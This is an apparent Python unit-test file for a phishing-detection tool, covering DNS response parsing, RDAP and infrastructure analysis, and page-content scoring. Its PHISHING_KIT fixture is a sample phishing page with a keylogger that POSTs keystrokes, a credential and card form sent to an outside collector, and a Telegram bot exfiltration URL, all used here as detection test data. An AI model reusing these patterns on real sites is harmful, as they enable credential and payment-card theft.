import struct
import unittest

from nexus_sentinel.detector import analyze_url_with_live_checks
from nexus_sentinel.dns_client import DNSError, build_query, parse_response
from nexus_sentinel.infrastructure import assemble_infrastructure, parse_rdap
from nexus_sentinel.page_intel import analyze_page, hamming_distance


def _answer(name_pointer: int, rtype: int, rdata: bytes, ttl: int = 300) -> bytes:
    return struct.pack(">HHHIH", 0xC000 | name_pointer, rtype, 1, ttl, len(rdata)) + rdata


class DNSClientTests(unittest.TestCase):
    def _response(self, query: bytes, answers: list[bytes], flags: int = 0x8180) -> bytes:
        header = struct.pack(">HHHHHH", struct.unpack(">H", query[:2])[0], flags, 1, len(answers), 0, 0)
        return header + query[12:] + b"".join(answers)

    def test_parses_a_ns_and_mx_records_with_compression(self) -> None:
        query = build_query("example.com", "A", 0x1234)
        packet = self._response(query, [_answer(12, 1, bytes([93, 184, 216, 34]))])
        self.assertEqual(parse_response(packet, 0x1234, "example.com", "A").values("A"), ["93.184.216.34"])

        query = build_query("example.com", "NS", 7)
        # "ns1" + pointer to example.com in the question section (offset 12)
        packet = self._response(query, [_answer(12, 2, b"\x03ns1\xc0\x0c")])
        self.assertEqual(parse_response(packet, 7, "example.com", "NS").values("NS"), ["ns1.example.com"])

        query = build_query("example.com", "MX", 9)
        packet = self._response(query, [_answer(12, 15, b"\x00\x0a\x04mail\xc0\x0c")])
        self.assertEqual(parse_response(packet, 9, "example.com", "MX").values("MX"), ["10 mail.example.com"])

    def test_rejects_spoofed_or_malformed_responses(self) -> None:
        query = build_query("example.com", "A", 1)
        packet = self._response(query, [_answer(12, 1, bytes(4))])
        with self.assertRaises(DNSError):
            parse_response(packet, 2, "example.com", "A")  # wrong ID
        with self.assertRaises(DNSError):
            parse_response(packet, 1, "evil.com", "A")  # wrong question
        looping = struct.pack(">HHHHHH", 1, 0x8180, 0, 1, 0, 0) + b"\xc0\x0c" + b"\x00" * 10
        with self.assertRaises(DNSError):
            parse_response(looping, 1, "example.com", "A")  # pointer loop

    def test_nxdomain_rcode_is_reported(self) -> None:
        query = build_query("missing.example", "A", 5)
        packet = self._response(query, [], flags=0x8183)
        self.assertEqual(parse_response(packet, 5, "missing.example", "A").rcode, "NXDOMAIN")


# Not a real credential: built at runtime so no token-shaped string sits in the source
# (secret scanners flag those). It only has to match the detector's bot-URL pattern.
FAKE_BOT_TOKEN = "123456789:" + "NOT-A-REAL-TOKEN-" + "x" * 8

PHISHING_KIT = """
<html><head><title>Sign in to your account</title>
<script src="https://code.jquery.com/jquery.js"></script>
<script src="https://cdn.evil-kit.top/k.js"></script>
<script>
gtag('config', 'G-ABCDEF1234');
var token = "https://api.telegram.org/botFAKE_BOT_TOKEN/sendMessage";
document.addEventListener('keydown', function(e){ buf += e.key; fetch('/k', {method:'POST', body: buf}); });
document.addEventListener('contextmenu', e => e.preventDefault());
</script></head>
<body><form action="https://collector.example.net/post.php" method="post">
<input type="email" name="email"><input type="password" name="pass"><input name="cvv">
</form><form action="mailto:drop@example.org"><input name="x"></form></body></html>
""".replace("FAKE_BOT_TOKEN", FAKE_BOT_TOKEN)

BENIGN = """
<html><head><title>Example Domain</title><script src="https://www.googletagmanager.com/gtag/js"></script></head>
<body><div><h1>Example Domain</h1><p>This domain is for use in examples.</p><a href="/more">More</a></div>
<form action="/search"><input type="text" name="q"></form></body></html>
"""


class PageIntelTests(unittest.TestCase):
    def test_phishing_kit_signals_are_extracted(self) -> None:
        intel = analyze_page(PHISHING_KIT, "https://login-secure.example.top/")
        finding_ids = {finding["id"] for finding in intel["script_findings"]}
        self.assertIn("telegram_exfiltration", finding_ids)
        self.assertIn("keylogger", finding_ids)
        self.assertIn("disable_right_click", finding_ids)
        evidence = next(f["evidence"] for f in intel["script_findings"] if f["id"] == "telegram_exfiltration")
        self.assertIn("<redacted>", evidence)
        self.assertNotIn("NOT-A-REAL-TOKEN", evidence)

        self.assertEqual(intel["form_action_hosts"], ["collector.example.net"])
        self.assertTrue(intel["form_to_email"])
        self.assertEqual(intel["credential_form_count"], 1)
        self.assertTrue(intel["forms"][0]["collects_card"])
        self.assertIn({"type": "google_tag", "value": "G-ABCDEF1234"}, intel["tracking_ids"])
        self.assertIn({"type": "telegram_bot", "value": "123456789"}, intel["tracking_ids"])
        self.assertEqual(intel["uncommon_script_hosts"], ["cdn.evil-kit.top"])

    def test_benign_page_has_no_script_findings(self) -> None:
        intel = analyze_page(BENIGN, "https://example.com/")
        self.assertEqual(intel["script_findings"], [])
        self.assertFalse(intel["form_to_email"])
        self.assertEqual(intel["form_action_hosts"], [])

    def test_template_fingerprint_matches_reused_kits(self) -> None:
        first = analyze_page(PHISHING_KIT, "https://a.example.top/")["fingerprints"]["dom_simhash"]
        variant = analyze_page(PHISHING_KIT.replace("Sign in", "Log in").replace("pass", "pw"), "https://b.example.xyz/")
        other = analyze_page(BENIGN * 3, "https://example.com/")["fingerprints"]["dom_simhash"]
        self.assertLessEqual(hamming_distance(first, variant["fingerprints"]["dom_simhash"]), 3)
        self.assertGreater(hamming_distance(first, other), 10)


class InfrastructureTests(unittest.TestCase):
    def test_rdap_registration_is_parsed(self) -> None:
        payload = {
            "events": [
                {"eventAction": "registration", "eventDate": "2020-01-02T03:04:05Z"},
                {"eventAction": "expiration", "eventDate": "2030-01-02T03:04:05Z"},
            ],
            "entities": [{"roles": ["registrar"], "vcardArray": ["vcard", [["version", {}, "text", "4.0"], ["fn", {}, "text", "Example Registrar, Inc."]]]}],
            "status": ["client transfer prohibited"],
        }
        parsed = parse_rdap(payload)
        self.assertEqual(parsed["registrar"], "Example Registrar, Inc.")
        self.assertGreater(parsed["age_days"], 365)

    def test_providers_and_certificate_age_are_derived(self) -> None:
        facts = {
            "host": "shop.example.com",
            "domain": "example.com",
            "dns": {"status": "ok", "a": ["104.16.1.1"], "aaaa": [], "cname": [], "ns": ["ana.ns.cloudflare.com"], "mx": []},
            "registration": {"status": "found", "age_days": 3},
        }
        infra = assemble_infrastructure(
            facts,
            fetch_peer_ip="104.16.1.1",
            tls={"verified": True, "issuer": "Let's Encrypt / R3", "not_before": "2020-01-01T00:00:00+00:00", "not_after": "2099-01-01T00:00:00+00:00"},
        )
        self.assertEqual(infra["providers"], ["cloudflare"])
        self.assertTrue(infra["tls"]["free_certificate_authority"])
        self.assertGreater(infra["tls"]["age_days"], 1000)
        self.assertEqual(infra["addresses"], [{"ip": "104.16.1.1", "public": True}])


class DetectorIntegrationTests(unittest.TestCase):
    def test_page_and_infrastructure_evidence_feed_the_score(self) -> None:
        def fetcher(_url):
            content = {"status": "fetched", **analyze_page(PHISHING_KIT, "https://acct-check.example.top/")}
            redirect = {"status": "fetched", "redirect_chain": []}
            infra = {"status": "collected", "registration": {"status": "found", "age_days": 4},
                     "tls": {"verified": False, "verification_error": "self-signed certificate"}}
            return content, redirect, infra

        result = analyze_url_with_live_checks("https://acct-check.example.top/", live_fetcher=fetcher)
        rules = {item["rule"]: item["category"] for item in result.score_breakdown}
        self.assertEqual(rules["script_exfiltration"], "content")
        self.assertEqual(rules["very_new_domain"], "infrastructure")
        self.assertIn("invalid_certificate", rules)
        self.assertIn("form_to_email", rules)
        self.assertEqual(result.classification, "phishing")
        self.assertEqual(result.infrastructure["registration"]["age_days"], 4)

    def test_two_value_fetchers_remain_supported(self) -> None:
        result = analyze_url_with_live_checks(
            "https://example.com", live_fetcher=lambda _url: ({"status": "fetched"}, {"status": "fetched"})
        )
        self.assertEqual(result.infrastructure["status"], "not_collected")


if __name__ == "__main__":
    unittest.main()
